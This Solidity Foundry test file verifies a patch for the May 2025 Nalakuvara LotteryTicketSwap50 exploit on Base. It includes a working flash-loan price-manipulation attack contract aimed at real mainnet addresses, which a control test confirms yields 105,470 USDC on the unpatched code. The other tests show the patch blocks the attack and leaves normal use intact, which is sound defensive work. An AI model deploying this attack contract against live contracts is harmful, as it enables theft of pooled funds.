// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the Nalakuvara / LotteryTicketSwap50 exploit (Base, May 2025).
//
// The fix (patch/fix.diff): transferToken() and DestructionOfLotteryTickets() get a
// poolNotTradedThisBlock modifier that reverts when the NATA/USDC pair's
// blockTimestampLast equals block.timestamp. Their swaps and liquidity moves (minimum
// amounts of 1) then run at the price the block started with, never at a price the
// caller skewed earlier in the same transaction.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/LotteryTicketSwap50.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-05-Nalakuvara_LotteryTicket50_exp --match-path test/Nalakuvara_LotteryTicket50_patch.sol -vv

address constant V3_POOL = 0xd0b53D9277642d899DF5C87A3966A349A798F224;
address constant PAIR = 0xaDcaaB077f636d74fd50FDa7f44ad41e20A21FEE;
address constant USDC_TOKEN = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
address constant LTS50 = 0x172119155a48DE766B126de95c2cb331D3A5c7C2;
address constant TICKET50 = 0xF9260Bb78d16286270e123642ca3DE1F2289783b;
address constant NATA = 0xb39392F4b6D92a6BD560Ed260C2c488081aAB8E9;

interface ILotteryTicketSwap50Patch {
    function transferToken(uint256 amount) external returns (bool);
    function DestructionOfLotteryTickets(uint256 _amountTickets) external returns (bool);
}

/// The DeFiHackLabs attack from test/Nalakuvara_LotteryTicket50_exp.sol (AttackerC), unchanged
/// apart from the names, so it can run against both versions.
contract NalakuvaraAttacker {
    address attacker;

    constructor() payable {
        attacker = msg.sender;
    }

    function attack() public {
        IUniswapV3Flash(V3_POOL).flash(address(this), 0, 2_930_000_000_000, "");
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata) external {
        IUSDC(USDC_TOKEN).transfer(PAIR, 2_800_000_000_000);
        IUniswapV2Pair(PAIR).swap(0, 71_500_000_000_000_000_000_000_000_000, address(this), "");
        IUSDC(USDC_TOKEN).approve(LTS50, 10_000_999_990_000_000_000_000_000_000);
        ILotteryTicketSwap50Patch(LTS50).transferToken(130_000_000_000);
        IERC20(NATA).transfer(PAIR, 71_500_000_000_000_000_000_000_000_000);
        IUniswapV2Pair(PAIR).swap(2_908_000_000_000, 0, address(this), "");
        IERC20(TICKET50).approve(LTS50, 1_000_000_000_000_000_000_000_000_000);
        for (uint256 i = 0; i < 130; i++) {
            ILotteryTicketSwap50Patch(LTS50).DestructionOfLotteryTickets(20_000_000);
        }
        IUSDC(USDC_TOKEN).transfer(V3_POOL, 2_931_750_000_000); // repay flash loan
        uint256 profit = IUSDC(USDC_TOKEN).balanceOf(address(this));
        IUSDC(USDC_TOKEN).transfer(attacker, profit);
    }

    receive() external payable {}
}

contract NalakuvaraLotteryTicket50PatchTest is Test {
    address constant ATTACKER = 0x3026C464d3Bd6Ef0CeD0D49e80f171b58176Ce32;
    string constant PATCHED_RUNTIME = "patch/runtime/0x172119155a48de766b126de95c2cb331d3a5c7c2.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 30_001_613 - 1);
        vm.deal(ATTACKER, 1 ether);
        vm.label(LTS50, "LotteryTicketSwap50");
        vm.label(PAIR, "NATA/USDC pair");
        vm.label(USDC_TOKEN, "USDC");
    }

    function _applyPatch() internal {
        vm.etch(LTS50, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (NalakuvaraAttacker ac) {
        // The fork state already has code at the attacker's CREATE address (the original
        // testExploit fails with CreateCollision for that reason), so deploy with CREATE2.
        vm.prank(ATTACKER);
        ac = new NalakuvaraAttacker{salt: keccak256("nalakuvara-patch"), value: 0.2 ether}();
    }

    function _usdc(address who) internal view returns (uint256) {
        return IUSDC(USDC_TOKEN).balanceOf(who);
    }

    function _lp(address who) internal view returns (uint256) {
        return IERC20(PAIR).balanceOf(who);
    }

    /// Control: on the original code the attacker walks away with 105,470 USDC and the
    /// contract's pooled LP (the backing of every ticket) shrinks.
    function test_vulnerable_attackProfits105470Usdc() public {
        uint256 lpBefore = _lp(LTS50);
        NalakuvaraAttacker ac = _deployAttacker();
        ac.attack();
        uint256 lpAfter = _lp(LTS50);
        emit log_named_decimal_uint("vulnerable: attacker USDC", _usdc(ATTACKER), 6);
        emit log_named_decimal_uint("vulnerable: LotteryTicketSwap50 LP before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: LotteryTicketSwap50 LP after", lpAfter, 18);
        assertEq(_usdc(ATTACKER), 105_470_000_000, "attacker profit");
        assertLt(lpAfter, lpBefore, "pooled LP is drained");
    }

    /// The patched contract: the same attack reverts at transferToken(), nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = _lp(LTS50);
        uint256 usdcBefore = _usdc(LTS50);
        (uint112 r0Before, uint112 r1Before,) = IUniswapV2Pair(PAIR).getReserves();
        uint256 ticketSupplyBefore = IERC20(TICKET50).totalSupply();

        NalakuvaraAttacker ac = _deployAttacker();
        vm.expectRevert(bytes("Pair already traded in this block"));
        ac.attack();

        (uint112 r0After, uint112 r1After,) = IUniswapV2Pair(PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker USDC", _usdc(ATTACKER), 6);
        emit log_named_decimal_uint("patched: LotteryTicketSwap50 LP", _lp(LTS50), 18);
        assertEq(_usdc(ATTACKER), 0, "attacker gains nothing");
        assertEq(_lp(LTS50), lpBefore, "pooled LP untouched");
        assertEq(_usdc(LTS50), usdcBefore, "contract USDC untouched");
        assertEq(r0After, r0Before, "pair USDC reserve unchanged");
        assertEq(r1After, r1Before, "pair NATA reserve unchanged");
        assertEq(IERC20(TICKET50).totalSupply(), ticketSupplyBefore, "no tickets minted");
    }

    /// The patch keeps the lottery working: a deposit mints tickets and adds liquidity, a
    /// second deposit in the same block waits for the next block, and a later redemption
    /// pays the fixed 0.994 x 50 USDC per ticket.
    function test_patched_depositAndRedeemStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        vm.startPrank(V3_POOL); // a large USDC holder at the fork block
        IUSDC(USDC_TOKEN).transfer(alice, 1_000e6);
        IUSDC(USDC_TOKEN).transfer(bob, 1_000e6);
        vm.stopPrank();

        uint256 lpBefore = _lp(LTS50);
        vm.startPrank(alice);
        IUSDC(USDC_TOKEN).approve(LTS50, 100e6);
        assertTrue(ILotteryTicketSwap50Patch(LTS50).transferToken(100e6));
        vm.stopPrank();
        assertEq(IERC20(TICKET50).balanceOf(alice), 2e6, "2 tickets minted");
        assertEq(_usdc(alice), 900e6, "alice paid 100 USDC");
        assertGt(_lp(LTS50), lpBefore, "deposit added liquidity");

        // alice's own deposit traded the pair in this block: bob has to wait one block
        vm.startPrank(bob);
        IUSDC(USDC_TOKEN).approve(LTS50, 50e6);
        vm.expectRevert(bytes("Pair already traded in this block"));
        ILotteryTicketSwap50Patch(LTS50).transferToken(50e6);
        vm.stopPrank();

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 2);
        vm.prank(bob);
        assertTrue(ILotteryTicketSwap50Patch(LTS50).transferToken(50e6));
        assertEq(IERC20(TICKET50).balanceOf(bob), 1e6, "bob got 1 ticket next block");

        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 2);
        vm.startPrank(alice);
        IERC20(TICKET50).approve(LTS50, 2e6);
        assertTrue(ILotteryTicketSwap50Patch(LTS50).DestructionOfLotteryTickets(2e6));
        vm.stopPrank();
        emit log_named_decimal_uint("patched: alice USDC after redeeming 2 tickets", _usdc(alice), 6);
        assertEq(IERC20(TICKET50).balanceOf(alice), 0, "tickets burned");
        assertEq(_usdc(alice), 900e6 + 99_400_000, "redemption pays 2 x 50 x 0.994 USDC");
    }
}
